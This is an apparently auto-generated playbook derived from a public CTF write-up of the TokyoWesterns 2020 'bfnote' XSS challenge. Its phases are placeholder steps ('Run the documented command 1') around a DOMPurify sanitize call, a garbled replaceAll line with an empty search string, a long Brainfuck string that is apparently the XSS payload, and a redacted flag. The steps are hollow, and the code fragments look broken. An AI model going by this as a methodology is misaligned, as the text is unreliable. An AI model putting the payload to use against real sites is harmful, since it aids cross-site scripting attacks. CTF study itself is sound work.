# bfnote

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-28F80643CCA1E1DF`
> Repository: p4-team/ctf
> Original path: 2020-09-19-tokyowesterns/bfnote/README.md
> Source: https://github.com/p4-team/ctf/blob/d7862e2c995fb04599a71f601d3fdababf52934b/2020-09-19-tokyowesterns/bfnote/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `xss`
**Platform:** 2020 09 19 Tokyowesterns
**Difficulty:** 

## Description

Public 2020 09 19 tokyowesterns write-up for bfnote.

## Concept

Public 2020 09 19 tokyowesterns write-up for bfnote.

## Objective

Reproduce the documented solution for bfnote and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Documented command 1
- Documented command 2
- Documented command 3
- Documented command 4

## Phases

### analysis: Documented command 1

Run the documented command 1 and inspect its output.

```javascript
document.getElementById('program').innerHTML = DOMPurify.sanitize(program).toString();
```

### exploitation: Documented command 2

Run the documented command 2 and inspect its output.

Documented artifact:
output = output.replaceAll('', '&gt;')

### exploitation: Documented command 3

Run the documented command 3 and inspect its output.

**Expected:** []----[---->+---.-[--->+.++++.------.-[--->+--.---[->++++-.-.++++[->++++.[--->++-----.+[-->++++.----[->++++.[---->+++++.--.+++++[->+++.-.---------.+++++++++++++..---.+++.[-->+++++.+[-->++++.-[->+++.[--->++-----.[----->++++.+++++++++++.------------.-[--->+-.--------.--------.+++++++++.++++++.[++>---.--[--->+-.-[--->+----.-------------.----.--[--->+-.+++[->+++.+[--->+++.-[--->+.-------.++++++++.--------.+++++++++.++++++.+[--->++.-.----[->+++.++++.------.-----[->++++.++.-[-->+++-.[->+++++++.-[-->+---.[--->++-.-.++++[->++++.[--->++-----.-[--->++-.----[->+++-.++++++++++++..----.+++.+[-->+.-----------..++[--->+++.[->+++.---.++++++.+++++++..----.[->++++++++++.[--->++-.----------.+++++++++++.+++[->+++.[->+++.+[->+++.++++.-[-->+.[->++-.--.-[++++>-----.--.++.-----------.-[--->+++.[-->+++++.-----[->++.[-->+-.----.+++++++.--.[->++-.--.-[-->+---.+++[->+++

### exploitation: Documented command 4

Run the documented command 4 and inspect its output.

Documented artifact:
<REDACTED_FLAG>

## Source

- Repository: `p4-team/ctf`
- Path: `2020-09-19-tokyowesterns/bfnote/README.md`
- Commit: `d7862e2c995fb04599a71f601d3fdababf52934b`
- URL: https://github.com/p4-team/ctf/blob/d7862e2c995fb04599a71f601d3fdababf52934b/2020-09-19-tokyowesterns/bfnote/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
